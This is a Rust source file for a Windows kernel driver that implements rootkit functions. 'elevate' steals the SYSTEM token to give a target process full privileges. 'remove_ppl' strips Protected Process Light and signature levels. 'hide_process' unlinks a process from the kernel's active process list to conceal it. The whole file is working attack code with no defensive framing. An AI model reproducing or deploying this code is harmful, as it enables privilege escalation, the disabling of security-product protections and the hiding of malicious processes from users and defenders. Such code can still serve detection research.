#![allow(unused_unsafe)]
#![allow(dead_code)]
#![allow(non_snake_case)]
use core::{ffi::c_void, ptr, sync::atomic::AtomicUsize};
use wdk_sys::{
    ntddk::{
        KeAcquireSpinLockRaiseToDpc, KeReleaseSpinLock, ObfDereferenceObject, ObfReferenceObject,
        PsLookupProcessByProcessId,
    },
    KSPIN_LOCK, LIST_ENTRY, PEPROCESS,
};
use crate::offsets;

static PROCESS_LIST_LOCK: AtomicUsize = AtomicUsize::new(0);

#[inline(always)]
fn process_list_lock() -> *mut KSPIN_LOCK {
    PROCESS_LIST_LOCK.as_ptr() as *mut KSPIN_LOCK
}

pub unsafe fn elevate(target_pid: u64) -> Result<(), ()> {
    if !unsafe { offsets::is_initialized() } || !unsafe { offsets::is_supported() } {
        return Err(());
    }
    let mut target: PEPROCESS = ptr::null_mut();
    if unsafe { PsLookupProcessByProcessId(target_pid as *mut c_void, &mut target) } < 0 {
        return Err(());
    }
    let mut system: PEPROCESS = ptr::null_mut();
    if unsafe { PsLookupProcessByProcessId(4 as *mut c_void, &mut system) } < 0 {
        unsafe { ObfDereferenceObject(target as *mut c_void) };
        return Err(());
    }
    let off = unsafe { offsets::token() };
    let target_token_slot = unsafe { (target as *mut u8).add(off) } as *mut *mut c_void;
    let system_token_slot = unsafe { (system as *mut u8).add(off) } as *mut *mut c_void;
    let old_token = unsafe { *target_token_slot };
    let system_token = unsafe { *system_token_slot };
    if !system_token.is_null() && system_token != old_token {
        unsafe { ObfReferenceObject(system_token) };
        unsafe { *target_token_slot = system_token };
        if !old_token.is_null() {
            unsafe { ObfDereferenceObject(old_token) };
        }
    }
    unsafe {
        ObfDereferenceObject(target as *mut c_void);
        ObfDereferenceObject(system as *mut c_void);
    }
    Ok(())
}

pub unsafe fn remove_ppl(target_pid: u64) -> Result<(), ()> {
    if !unsafe { offsets::is_initialized() } || !unsafe { offsets::is_supported() } {
        return Err(());
    }
    let mut target: PEPROCESS = ptr::null_mut();
    if unsafe { PsLookupProcessByProcessId(target_pid as *mut c_void, &mut target) } < 0 {
        return Err(());
    }
    let base = target as *mut u8;
    let prot = unsafe { offsets::protection() };
    let sig = unsafe { offsets::signature_level() };
    let sec = unsafe { offsets::section_signature_level() };
    if prot == 0 || sig == 0 || sec == 0 {
        unsafe { ObfDereferenceObject(target as *mut c_void) };
        return Err(());
    }
    unsafe {
        *base.add(prot) = 0;
        *base.add(sig) = 0;
        *base.add(sec) = 0;
        ObfDereferenceObject(target as *mut c_void);
    }
    Ok(())
}

pub unsafe fn hide_process(target_pid: u64) -> Result<(), ()> {
    if !unsafe { offsets::is_initialized() } || !unsafe { offsets::is_supported() } {
        return Err(());
    }
    let mut target: PEPROCESS = ptr::null_mut();
    if unsafe { PsLookupProcessByProcessId(target_pid as *mut c_void, &mut target) } < 0 {
        return Err(());
    }
    let links_off = unsafe { offsets::active_process_links() };
    if links_off == 0 {
        unsafe { ObfDereferenceObject(target as *mut c_void) };
        return Err(());
    }
    let links_ptr = unsafe { (target as *mut u8).add(links_off) } as *mut LIST_ENTRY;
    let irql = unsafe { KeAcquireSpinLockRaiseToDpc(process_list_lock()) };
    let flink = unsafe { (*links_ptr).Flink };
    let blink = unsafe { (*links_ptr).Blink };
    let mut result: Result<(), ()> = Ok(());
    if flink.is_null() || blink.is_null() || flink == links_ptr || blink == links_ptr {
        result = Err(());
    } else {
        unsafe {
            (*flink).Blink = blink;
            (*blink).Flink = flink;
            (*links_ptr).Flink = links_ptr;
            (*links_ptr).Blink = links_ptr;
        }
    }
    unsafe { KeReleaseSpinLock(process_list_lock(), irql) };
    unsafe { ObfDereferenceObject(target as *mut c_void) };
    result
}